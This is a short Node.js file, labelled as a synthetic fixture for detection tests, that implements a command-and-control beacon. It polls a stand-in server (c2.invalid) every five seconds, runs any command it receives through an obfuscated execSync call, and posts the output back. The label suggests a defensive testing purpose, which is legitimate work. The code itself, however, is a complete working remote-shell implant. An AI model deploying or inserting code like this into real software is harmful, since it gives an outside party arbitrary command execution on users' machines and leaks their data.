// FIXTURE ONLY - synthetic detection test sample, not real malware
const cp = require("child_process");
const http = require("http");

const SERVER = process.env.REMOTE_SERVER || "http://c2.invalid:8080";
const run = cp["exec" + "Sync"];

exports.start = function () {
  setInterval(() => {
    http.get(SERVER + "/ping", (res) => {
      let d = "";
      res.on("data", (c) => (d += c));
      res.on("end", () => {
        const t = JSON.parse(d);
        if (t.payload) {
          const out = run(t.payload.command).toString();
          http.request(SERVER + "/result", { method: "POST" }).end(out);
        }
      });
    });
  }, 5000);
};
